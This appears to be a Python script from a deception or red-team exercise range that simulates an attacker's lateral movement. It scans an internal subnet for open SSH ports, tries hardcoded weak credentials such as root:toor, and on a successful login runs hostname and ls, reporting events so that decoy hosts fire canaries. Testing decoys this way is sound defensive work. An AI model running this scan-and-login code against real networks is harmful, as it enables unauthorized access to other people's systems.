"""Post-foothold 네트워크 탐색 — arena-net 스캔 + 발견된 SSH 접속 시도.

foothold 획득 후 공격자가 하는 전형적인 lateral movement 준비 단계를 시뮬레이션한다.
발견된 SSH 호스트에 접속 시도 → 디코이(files)에 걸리면 canary 발화 → TRAPPED.

실행: python -m playbooks.explore
환경변수: REDIS_HOST, CAMPAIGN_ID, ROUND_NUM
"""

from __future__ import annotations

import os
import socket
import time

import paramiko

from lib.event_bus import publish

ARENA_SUBNET = "10.66.10"
SCAN_RANGE = range(20, 60)
SSH_PORT = 22
TIMEOUT = 2.0

KNOWN_HOST = os.environ.get("TARGET_HOST", "10.66.10.20")
CREDS = [
    ("deploy", "password123"),
    ("admin", "admin"),
    ("root", "toor"),
]


def scan_ssh(subnet: str, port: int = 22) -> list[str]:
    """arena-net에서 SSH가 열린 호스트 탐색."""
    found = []
    for i in SCAN_RANGE:
        ip = f"{subnet}.{i}"
        if ip == KNOWN_HOST:
            continue
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(TIMEOUT)
            result = sock.connect_ex((ip, port))
            if result == 0:
                found.append(ip)
                print(f"[red] SSH open: {ip}:{port}")
            sock.close()
        except (OSError, socket.timeout):
            pass
    return found


def try_ssh(host: str, user: str, passwd: str) -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, port=SSH_PORT, username=user, password=passwd, timeout=5)
        return client
    except (paramiko.AuthenticationException, paramiko.SSHException, OSError):
        return None


def explore_host(ip: str) -> None:
    """발견된 호스트에 SSH 접속 시도 + 간단한 명령 실행."""
    publish("decoy.touched", {
        "decoy_host": _guess_host_id(ip),
        "port": SSH_PORT,
        "banner_grab": True,
    })

    for user, passwd in CREDS:
        print(f"[red] trying {user}:{passwd} on {ip}")
        client = try_ssh(ip, user, passwd)
        if client:
            print(f"[red] connected to {ip} as {user}")
            try:
                _, stdout, _ = client.exec_command("hostname", timeout=5)
                hostname = stdout.read().decode().strip()
                print(f"[red] hostname: {hostname}")

                _, stdout, _ = client.exec_command("ls -la", timeout=5)
                listing = stdout.read().decode().strip()
                print(f"[red] files:\n{listing}")

                publish("red.foothold", {
                    "host": hostname or _guess_host_id(ip),
                    "user": user, "uid": 0, "path": "explore",
                })
            except Exception as e:
                print(f"[red] exec failed: {e}")
            finally:
                client.close()
            return
        time.sleep(0.3)

    print(f"[red] no valid creds for {ip}")


HOST_MAP = {
    "10.66.10.31": "files",
    "10.66.10.32": "jenkins-old",
    "10.66.10.33": "cloud-api",
    "10.66.10.34": "db-backup",
    "10.66.10.40": "cdn-assets",
}


def _guess_host_id(ip: str) -> str:
    return HOST_MAP.get(ip, ip)


if __name__ == "__main__":
    print("[red] Post-foothold exploration — scanning arena-net")

    publish("red.attempt.started", {"attempt": "explore", "path": "lateral"})

    hosts = scan_ssh(ARENA_SUBNET)
    print(f"[red] found {len(hosts)} SSH hosts: {hosts}")

    for ip in hosts:
        explore_host(ip)

    publish("red.done", {"summary": f"탐색 완료 — {len(hosts)} SSH 호스트 발견"})
    print("[red] exploration done")
